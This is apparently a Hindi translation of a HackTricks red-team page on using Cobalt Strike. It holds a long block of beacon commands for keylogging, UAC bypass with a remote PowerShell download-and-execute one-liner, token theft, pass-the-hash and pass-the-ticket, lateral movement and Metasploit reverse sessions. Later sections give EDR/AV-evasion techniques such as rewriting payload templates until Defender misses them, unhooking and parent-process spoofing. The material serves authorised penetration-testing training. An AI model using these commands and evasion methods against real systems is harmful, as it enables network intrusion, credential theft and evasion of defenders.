# <span class="translation-source-anchor" id="cobalt-strike"></span>कोबाल्ट स्ट्राइक

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>लिसनर

### <span class="translation-source-anchor" id="c2-listeners"></span>C2 लिसनर

`Cobalt Strike -> Listeners -> Add/Edit` फिर आप चुन सकते हैं कि कहाँ सुनना है, किस प्रकार के बीकन का उपयोग करना है (http, dns, smb...) और भी बहुत कुछ।

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>पीयर-टू-पीयर लिसनर

इन लिसनर के बीकन को सीधे C2 से बात करने की ज़रूरत नहीं होती; वे अन्य बीकन के ज़रिए उससे संवाद कर सकते हैं।

`Cobalt Strike -> Listeners -> Add/Edit` फिर आपको TCP या SMB बीकन चुनने होंगे

* **TCP बीकन चुने गए पोर्ट पर एक लिसनर सेट करेगा**। TCP बीकन से कनेक्ट करने के लिए किसी अन्य बीकन से `connect <ip> <port>` कमांड का उपयोग करें
* **SMB बीकन चुने गए नाम वाले पाइपनेम पर सुनेगा**। SMB बीकन से कनेक्ट करने के लिए आपको `link [target] [pipe]` कमांड का उपयोग करना होगा।

### <span class="translation-source-anchor" id="generate--host-payloads"></span>पेलोड जनरेट और होस्ट करें

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>फ़ाइलों में पेलोड जनरेट करें

`Attacks -> Packages ->`

* HTA फ़ाइलों के लिए **`HTMLApplication`**
* मैक्रो वाले Office दस्तावेज़ के लिए **`MS Office Macro`**
* .exe, .dll या सेवा .exe के लिए **`Windows Executable`**
* **`Windows Executable (S)`** एक **स्टेजलेस** .exe, .dll या सेवा .exe के लिए (स्टेज्ड की तुलना में स्टेजलेस बेहतर है, IoC कम होते हैं)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>पेलोड जनरेट और होस्ट करें

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` इससे cobalt strike से बीकन डाउनलोड करने के लिए bitsadmin, exe, powershell और python जैसे फ़ॉर्मैट में स्क्रिप्ट/एक्ज़ीक्यूटेबल जनरेट होगा

#### <span class="translation-source-anchor" id="host-payloads"></span>पेलोड होस्ट करें

यदि आपके पास वह फ़ाइल पहले से है जिसे आप वेब सर्वर पर होस्ट करना चाहते हैं, तो बस `Attacks -> Web Drive-by -> Host File` पर जाएँ और होस्ट करने के लिए फ़ाइल तथा वेब सर्वर कॉन्फ़िगरेशन चुनें।

### <span class="translation-source-anchor" id="beacon-options"></span>बीकन विकल्प

<details>
<summary>बीकन विकल्प और कमांड</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>कस्टम इम्प्लांट / Linux बीकन

- किसी कस्टम एजेंट को पंजीकरण/चेक-इन करने और कार्य प्राप्त करने के लिए केवल Cobalt Strike Team Server HTTP/S प्रोटोकॉल (डिफ़ॉल्ट malleable C2 प्रोफ़ाइल) के साथ संवाद करना होता है। कार्यों और आउटपुट के लिए Cobalt Strike UI का पुनः उपयोग करने हेतु प्रोफ़ाइल में परिभाषित समान URI/हेडर/मेटाडेटा क्रिप्टो लागू करें।<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- एक Aggressor Script (जैसे, `CustomBeacon.cna`) गैर-Windows बीकन के लिए पेलोड जनरेशन को रैप कर सकती है, ताकि ऑपरेटर लिसनर चुन सकें और GUI से सीधे ELF पेलोड बना सकें।
- Team Server के लिए उपलब्ध Linux टास्क हैंडलर के उदाहरण: `sleep`, `cd`, `pwd`, `shell` (मनमाने कमांड निष्पादित करता है), `ls`, `upload`, `download` और `exit`। ये Team Server द्वारा अपेक्षित टास्क ID से मेल खाते हैं और सही फ़ॉर्मैट में आउटपुट लौटाने के लिए इन्हें सर्वर-साइड पर लागू करना आवश्यक है।
- Linux पर BOF सपोर्ट, Beacon Object Files को प्रोसेस के भीतर [TrustedSec का ELFLoader](https://github.com/trustedsec/ELFLoader) इस्तेमाल करके लोड करने से जोड़ा जा सकता है (यह Outflank-शैली के BOF को भी सपोर्ट करता है), जिससे नए प्रोसेस शुरू किए बिना, मॉड्यूलर पोस्ट-एक्सप्लॉइटेशन इम्प्लांट के संदर्भ/विशेषाधिकारों में चल सकता है।<sup>[[2]](#references)[[3]](#references)</sup>
  अलग BOF टास्किंग उदाहरण के साथ Linux लोडर-फ़ॉर्मैट और प्रोसेस-बाउंड्री संबंधी सावधानियों के लिए, [Linux BOF लोडर फ़ॉर्मैट और प्रोसेस बाउंड्री](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries) देखें।
- Windows Beacons के साथ पिवटिंग की समान क्षमता बनाए रखने के लिए कस्टम बीकन में SOCKS हैंडलर एम्बेड करें: जब ऑपरेटर `socks <port>` चलाए, तो इम्प्लांट को एक लोकल प्रॉक्सी खोलना चाहिए, जो ऑपरेटर के टूल्स को समझौता किए गए Linux होस्ट से होकर आंतरिक नेटवर्क तक पहुँचाए।

## <span class="translation-source-anchor" id="opsec"></span>ऑपरेशनल सुरक्षा

### <span class="translation-source-anchor" id="execute-assembly"></span>असेंबली निष्पादित करें

**`execute-assembly`** बताए गए प्रोग्राम को निष्पादित करने के लिए रिमोट प्रोसेस इंजेक्शन का इस्तेमाल करके एक **बलिदानी प्रोसेस** का उपयोग करता है। यह बहुत शोरगुल वाला तरीका है, क्योंकि किसी प्रोसेस के भीतर इंजेक्ट करने के लिए कुछ Windows API का इस्तेमाल होता है, जिनकी जाँच हर EDR करता है। हालाँकि, कुछ कस्टम टूल हैं जिनसे उसी प्रोसेस में कुछ लोड किया जा सकता है:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Cobalt Strike में आप BOF (Beacon Object Files) का भी उपयोग कर सकते हैं: [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Aggressor script `https://github.com/outflanknl/HelpColor` Cobalt Strike में `helpx` कमांड बनाएगी, जो कमांड के रंगों से बताएगी कि वे BOF (हरा), Frok&Run (पीला) आदि हैं, या ProcessExecution, इंजेक्शन आदि (लाल) हैं। इससे यह जानने में मदद मिलती है कि कौन-से कमांड अधिक गुप्त हैं।

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>आधुनिक इन-प्रोसेस पोस्ट-एक्ज़ीक्यूशन

जब क्लासिक COFF BOF पर बहुत अधिक सीमाएँ हों, तो हाल के संस्करण दो विकल्प देते हैं:

- **Beacon Interpreter** Team Server पर C को इंटरमीडिएट बाइटकोड में कंपाइल करता है और उसे Beacon में एम्बेड की गई VM में निष्पादित करता है। बाइटकोड नेटिव एक्ज़ीक्यूटेबल कोड के बजाय डेटा बना रहता है, इसलिए BOF लोड करने के लिए सामान्यतः आवश्यक अतिरिक्त एक्ज़ीक्यूटेबल मेमोरी आवंटन और RW से RX अनुमति परिवर्तन से बचा जा सकता है। स्क्रिप्ट Beacon API इंपोर्ट कर सकती हैं और BOF-शैली के Dynamic Function Resolution (DFR) प्रोटोटाइप घोषित कर सकती हैं।
- **BOF-PE** मौजूदा Beacon में एक पूरा EXE या DLL लोड करता है। यह फ़ॉर्मैट सामान्य PE इंपोर्ट, अपवाद हैंडलिंग, अधिक समृद्ध C++ और बाहरी लाइब्रेरी को सपोर्ट करता है, साथ ही Beacon API को भी बनाए रखता है। यह छोटे COFF BOF से अधिक भारी है, इसलिए इसका उपयोग तभी करें जब अतिरिक्त रनटाइम उपयोगी हो।

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

ये तरीके लोडर से जुड़े संकेतों को कम करते हैं, न कि स्क्रिप्ट की कार्रवाइयों या Windows API कॉल से उत्पन्न टेलीमेट्री को।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>उपयोगकर्ता के रूप में कार्य करें

आप `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents` जैसी घटनाएँ जाँच सकते हैं: 

- Security EID 4624 - सामान्य कामकाजी घंटे जानने के लिए सभी इंटरैक्टिव लॉगऑन जाँचें।
- System EID 12,13 - शटडाउन/स्टार्टअप/स्लीप की आवृत्ति जाँचें।
- Security EID 4624/4625 - आने वाले वैध/अवैध NTLM प्रयासों की जाँच करें।
- Security EID 4648 - यह इवेंट तब बनता है जब लॉगिन करने के लिए सादे-पाठ क्रेडेंशियल का उपयोग किया जाता है। यदि इसे किसी प्रक्रिया ने जनरेट किया है, तो बाइनरी में संभावित रूप से क्रेडेंशियल किसी कॉन्फ़िग फ़ाइल या कोड के भीतर स्पष्ट टेक्स्ट में मौजूद हो सकते हैं।

cobalt strike से `jump` का उपयोग करते समय, नई प्रक्रिया को अधिक वैध दिखाने के लिए `wmi_msbuild` विधि का उपयोग करना बेहतर है।

### <span class="translation-source-anchor" id="use-computer-accounts"></span>कंप्यूटर खातों का उपयोग करें

डिफेंडरों के लिए उपयोगकर्ताओं के अजीब व्यवहारों की जाँच करना आम है, और **वे सेवा खातों और `*$` जैसे कंप्यूटर खातों को अपनी निगरानी से बाहर रखते हैं**। आप पार्श्व गति या विशेषाधिकार वृद्धि के लिए इन खातों का उपयोग कर सकते हैं।

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>स्टेजलेस पेलोड का उपयोग करें

स्टेजलेस पेलोड, स्टेज्ड पेलोड की तुलना में कम शोर करते हैं, क्योंकि उन्हें C2 सर्वर से दूसरा स्टेज डाउनलोड करने की आवश्यकता नहीं होती। इसका अर्थ है कि शुरुआती कनेक्शन के बाद वे कोई नेटवर्क ट्रैफ़िक उत्पन्न नहीं करते, जिससे नेटवर्क-आधारित सुरक्षा उपायों द्वारा उनका पता लगने की संभावना कम हो जाती है।

### <span class="translation-source-anchor" id="tokens--token-store"></span>टोकन और टोकन स्टोर

टोकन चुराते या जनरेट करते समय सावधान रहें, क्योंकि EDR थ्रेड टोकन की गणना करके प्रक्रिया के भीतर **किसी दूसरे उपयोगकर्ता का टोकन** या यहाँ तक कि SYSTEM का टोकन भी पहचान सकता है।

इससे टोकन को **प्रति बीकन** संग्रहीत किया जा सकता है, ताकि एक ही टोकन को बार-बार चुराने की आवश्यकता न पड़े। यह पार्श्व गति के लिए या तब उपयोगी है जब आपको चुराए गए टोकन का कई बार उपयोग करना हो:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store दिखाएँ
- `token-store use <id>`
- `token-store remove <id>`
- टोकन-स्टोर से सब हटाएँ

पार्श्व गति करते समय, आम तौर पर नया टोकन **जनरेट करने या पास-द-हैश हमला करने के बजाय टोकन चुराना बेहतर** होता है।

### <span class="translation-source-anchor" id="guardrails"></span>गार्डरेल्स

Cobalt Strike में **गार्डरेल्स** नाम की एक सुविधा है, जो कुछ ऐसे कमांड या कार्रवाइयों के उपयोग को रोकने में मदद करती है जिनका पता डिफेंडर लगा सकते हैं। गार्डरेल्स को विशिष्ट कमांड, जैसे `make_token`, `jump`, `remote-exec` और अन्य कमांडों को ब्लॉक करने के लिए कॉन्फ़िगर किया जा सकता है, जिनका उपयोग आम तौर पर पार्श्व गति या विशेषाधिकार वृद्धि के लिए होता है।

इसके अलावा, रिपॉज़िटरी [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) में कुछ जाँच और सुझाव भी हैं, जिन पर पेलोड चलाने से पहले विचार किया जा सकता है।

### <span class="translation-source-anchor" id="tickets-encryption"></span>टिकट एन्क्रिप्शन

AD में टिकटों के एन्क्रिप्शन को लेकर सावधान रहें। डिफ़ॉल्ट रूप से, कुछ टूल Kerberos टिकटों के लिए RC4 एन्क्रिप्शन का उपयोग करते हैं, जो AES एन्क्रिप्शन से कम सुरक्षित है; और डिफ़ॉल्ट रूप से, अद्यतन वातावरण AES का उपयोग करेंगे। कमजोर एन्क्रिप्शन एल्गोरिदम की निगरानी कर रहे डिफेंडर इसका पता लगा सकते हैं।

### <span class="translation-source-anchor" id="avoid-defaults"></span>डिफ़ॉल्ट सेटिंग से बचें

Cobalt Stricke का उपयोग करते समय, डिफ़ॉल्ट रूप से SMB पाइपों के नाम `msagent_####` और `"status_####` होंगे। इन नामों को बदलें। Cobal Strike में मौजूदा पाइपों के नाम कमांड `ls \\.\pipe\` से देखे जा सकते हैं।

इसके अलावा, SSH सत्रों में `\\.\pipe\postex_ssh_####` नाम की एक पाइप बनाई जाती है। इसे `set ssh_pipename "<new_name>";` से बदलें।

पोएक्स्ट शोषण हमले में भी `\\.\pipe\postex_####` पाइपों को `set pipename "<new_name>"` से बदला जा सकता है।

Cobalt Strike प्रोफ़ाइलों में आप ये चीज़ें भी बदल सकते हैं:

- `rwx` का उपयोग करने से बचना
- `process-inject {...}` ब्लॉक में प्रोसेस इंजेक्शन का व्यवहार कैसे काम करता है (कौन-से API उपयोग किए जाएंगे)
- `post-ex {…}` ब्लॉक में “शाखा बनाकर चलाने” का तरीका
- स्लीप का समय
- मेमोरी में लोड की जाने वाली बाइनरी का अधिकतम आकार
- `stage {...}` ब्लॉक के साथ मेमोरी फ़ुटप्रिंट और DLL की सामग्री
- नेटवर्क ट्रैफ़िक

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask और BeaconGate

Sleepmask, निष्क्रिय रहने के दौरान Beacon और उसके ट्रैक किए गए हीप आवंटनों को रूपांतरित करता है, फिर कार्य निष्पादन के लिए उन्हें पुनर्स्थापित करता है। मौजूदा रिलीज़ में डिफ़ॉल्ट रूप से बचावकारी तरीका उपलब्ध है, लेकिन जब मेमोरी लेआउट, आवंटन या कॉल-स्टैक की ज़रूरतें अलग हों, तब कस्टम Sleepmask BOF उपयोगी बने रहते हैं। 4.13 से, डिफ़ॉल्ट Sleepmask, BeaconGate के ज़रिए प्रॉक्सी किए गए API के रिटर्न एड्रेस को भी स्पूफ़ करता है।<sup>[[8]](#references)</sup>

**BeaconGate** इस डिज़ाइन को `Sleep` से आगे बढ़ाता है: चुने हुए WinAPI कॉल को `FUNCTION_CALL` संरचनाओं के रूप में दर्शाया जाता है और Sleepmask BOF को भेजा जाता है, जो कॉल निष्पादित करते समय Beacon को मास्क कर सकता है। प्रोफ़ाइल किसी समूह (`Comms`, `Core`, `Cleanup` या `All`) के लिए गेटिंग कर सकती है या केवल अलग-अलग API के लिए:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

`beacon_gate` के अंतर्गत सूचीबद्ध API के लिए, गेट को `syscall_method` पर प्राथमिकता मिलती है; सूची में शामिल न किए गए API अब भी कॉन्फ़िगर किए गए syscall method का उपयोग कर सकते हैं। `beacon_gate disable` और `beacon_gate enable` रनटाइम पर इस सुविधा को चालू-बंद करते हैं। बिना सोचे-समझे `All` को सक्षम न करें: `ps` जैसे कमांड बार-बार `OpenProcess`/`CloseHandle` कॉल करते हैं और जब हर कॉल Beacon को मास्क और अनमास्क करती है, तो CPU का उपयोग अचानक बढ़ सकता है। Sleepmask-VS, कस्टम गेट को लाइव इम्प्लांट के ज़रिए बार-बार जाँचे बिना डीबग करने के लिए Beacon/Sleepmask की मॉक स्थिति उपलब्ध कराता है।<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>शोर करने वाले प्रोसेस इंजेक्शन

किसी प्रोसेस में कोड इंजेक्ट करना आमतौर पर बहुत ज़्यादा शोर करता है, क्योंकि **आम तौर पर कोई नियमित प्रोसेस यह काम नहीं करता और इसे करने के तरीके बहुत सीमित हैं**। इसलिए, व्यवहार-आधारित डिटेक्शन सिस्टम इसे पहचान सकते हैं। इसके अलावा, नेटवर्क में **ऐसे थ्रेड ढूँढ़ने के लिए स्कैन करने वाले EDR भी इसे पहचान सकते हैं जिनका कोड डिस्क पर मौजूद नहीं है** (हालाँकि JIT का उपयोग करने वाले ब्राउज़र जैसी प्रोसेस में ऐसा आम है)। उदाहरण: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | PID और PPID के संबंध

नई प्रोसेस शुरू करते समय, डिटेक्शन से बचने के लिए प्रोसेस के बीच **सामान्य पैरेंट-चाइल्ड** संबंध बनाए रखना ज़रूरी है। अगर svchost.exec, iexplorer.exe चला रहा हो, तो यह संदेहास्पद लगेगा, क्योंकि सामान्य Windows वातावरण में svchost.exe, iexplorer.exe का पैरेंट नहीं होता।

जब Cobalt Strike में डिफ़ॉल्ट रूप से कोई नया Beacon शुरू किया जाता है, तो नए लिसनर को चलाने के लिए **`rundll32.exe`** का उपयोग करने वाली एक प्रोसेस बनाई जाती है। यह बहुत स्टील्थी नहीं है और EDR इसे आसानी से पहचान सकते हैं। इसके अलावा, `rundll32.exe` बिना किसी आर्ग्युमेंट के चलता है, जिससे यह और भी संदेहास्पद हो जाता है।

निम्नलिखित Cobalt Strike कमांड से, आप नया beacon शुरू करने के लिए कोई अलग प्रक्रिया निर्दिष्ट कर सकते हैं, जिससे उसका पता लगाना कठिन हो जाता है:

```bash
spawnto x86 svchost.exe
```

आप प्रोफ़ाइल में यह सेटिंग **`spawnto_x86` और `spawnto_x64`** भी बदल सकते हैं।

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>हमलावरों के ट्रैफ़िक को प्रॉक्सी करना

हमलावरों को कभी-कभी Linux मशीनों पर भी स्थानीय रूप से टूल चलाने और पीड़ितों का ट्रैफ़िक उस टूल तक पहुँचाने की आवश्यकता होती है (उदाहरण के लिए, NTLM relay)।

इसके अलावा, कभी-कभी pass-the-hash या pass-the-ticket हमला करने के लिए हमलावर के लिए **इस हैश या टिकट को अपने LSASS प्रोसेस में स्थानीय रूप से जोड़ना** और फिर पीड़ित मशीन के LSASS प्रोसेस में बदलाव करने के बजाय उसी से आगे बढ़ना अधिक गुप्त होता है।

हालाँकि, **जनरेट किए गए ट्रैफ़िक के मामले में सावधान रहें**, क्योंकि हो सकता है कि आप अपने बैकडोर प्रोसेस से असामान्य ट्रैफ़िक (Kerberos?) भेज रहे हों। इसके लिए आप ब्राउज़र प्रोसेस पर जा सकते हैं (हालाँकि किसी प्रोसेस में खुद को इंजेक्ट करते हुए पकड़े जा सकते हैं, इसलिए ऐसा करने का कोई गुप्त तरीका सोचें)।


### <span class="translation-source-anchor" id="avoiding-avs"></span>AV से बचना

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>AV/AMSI/ETW बायपास

यह पृष्ठ देखें:


{{#ref}}
av-bypass.md
{{#endref}}


#### <span class="translation-source-anchor" id="artifact-kit"></span>आर्टिफ़ैक्ट किट

आमतौर पर `/opt/cobaltstrike/artifact-kit` में आपको कोड और पहले से संकलित टेम्पलेट ( `/src-common` में) मिलेंगे, जिनका उपयोग Cobalt Strike बाइनरी beacon जनरेट करने के लिए करेगा।

जनरेट किए गए बैकडोर (या सिर्फ़ संकलित टेम्पलेट) के साथ [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) का उपयोग करके आप पता लगा सकते हैं कि Defender को क्या अलर्ट करने पर मजबूर कर रहा है। आमतौर पर यह कोई स्ट्रिंग होती है। इसलिए आप बस बैकडोर जनरेट करने वाले कोड में बदलाव कर सकते हैं, ताकि वह स्ट्रिंग अंतिम बाइनरी में न आए।

कोड में बदलाव करने के बाद, उसी डायरेक्टरी से `./build.sh` चलाएँ और `dist-pipe/` फ़ोल्डर को Windows क्लाइंट में `C:\Tools\cobaltstrike\ArtifactKit` पर कॉपी करें।

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

आक्रामक स्क्रिप्ट `dist-pipe\artifact.cna` लोड करना न भूलें, ताकि Cobalt Strike को बताया जा सके कि डिस्क से हमारे इच्छित संसाधनों का उपयोग करना है, न कि पहले से लोड किए गए संसाधनों का।

#### <span class="translation-source-anchor" id="resource-kit"></span>संसाधन किट

ResourceKit फ़ोल्डर में Cobalt Strike के स्क्रिप्ट-आधारित पेलोड के टेम्पलेट होते हैं, जिनमें PowerShell, VBA और HTA शामिल हैं।

टेम्पलेट के साथ [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) का उपयोग करके आप पता लगा सकते हैं कि Defender (इस मामले में AMSI) को क्या पसंद नहीं आ रहा है और उसमें बदलाव कर सकते हैं:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

पता लगी पंक्तियों में बदलाव करके ऐसा टेम्पलेट बनाया जा सकता है, जिसका पता न लगाया जाए।

आक्रामक स्क्रिप्ट `ResourceKit\resources.cna` लोड करना न भूलें, ताकि Cobalt Strike को बताया जा सके कि डिस्क से हमारे इच्छित संसाधनों का उपयोग करना है, न कि पहले से लोड किए गए संसाधनों का।

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>फ़ंक्शन हुक | Syscall

फ़ंक्शन हुकिंग, ERD द्वारा दुर्भावनापूर्ण गतिविधि का पता लगाने का एक बहुत आम तरीका है। Cobalt Strike, **syscalls** का उपयोग करके मानक Windows API कॉल को बायपास करने देता है—इसके लिए **`None`** कॉन्फ़िगरेशन का उपयोग करें; या **`Direct`** सेटिंग के साथ किसी फ़ंक्शन का `Nt*` संस्करण इस्तेमाल करें; या फिर malleable प्रोफ़ाइल में **`Indirect`** विकल्प के साथ `Nt*` फ़ंक्शन को बस पार कर जाएँ। सिस्टम के आधार पर, एक विकल्प दूसरे से ज़्यादा गुप्त हो सकता है।

इसे प्रोफ़ाइल में या **`syscall-method`** कमांड का उपयोग करके सेट किया जा सकता है

 हालाँकि, इससे बहुत अधिक शोर भी हो सकता है।

फ़ंक्शन हुक को बायपास करने के लिए Cobalt Strike द्वारा दिया गया एक विकल्प इन हुक को हटाना है: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof)।

आप यह भी जाँच सकते हैं कि कौन-से फ़ंक्शन [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) या [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector) से हुक किए गए हैं




<details>
<summary>Cobalt Strike के विविध कमांड</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Cobalt Strike Linux Beacon (कस्टम इम्प्लांट PoC)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader और Linux BOFs](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix BOF टेम्पलेट](https://github.com/outflanknl/nix_bof_template)
